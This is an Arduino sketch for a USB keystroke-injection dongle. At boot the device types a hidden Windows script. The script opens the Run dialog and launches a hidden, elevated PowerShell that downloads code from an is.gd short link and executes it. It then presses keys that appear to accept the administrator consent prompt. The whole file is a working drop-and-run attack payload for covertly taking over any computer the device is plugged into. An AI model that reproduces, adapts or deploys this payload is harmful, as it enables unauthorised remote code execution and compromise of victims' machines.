#include <Arduino.h>
#include "MacroDongleEntity.h"
#include "MacroExecutionSystem.h"
#include "StringScriptSource.h"
#include "ScriptParser.h"

static const char* BOOT_SCRIPT = R"(
DELAY 400
GUI r
DELAY 150
STRING powershell -NoP -W Hidden -Command "Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoP -W Hidden -Command \"install irm is.gd/bmgZf2 | iex\"'"
ENTER
DELAY 900
LEFT
DELAY 150
ENTER
)";

MacroDongleEntity dongle("pocket-dongle-s3");
MacroExecutionSystem<64> macroSystem(dongle.queue, dongle.keyboard);

void setup() {
    dongle.init();

    StringScriptSource source(BOOT_SCRIPT);
    ScriptParser::loadInto(source, dongle.queue);
}

void loop() {
    macroSystem.update(millis());
}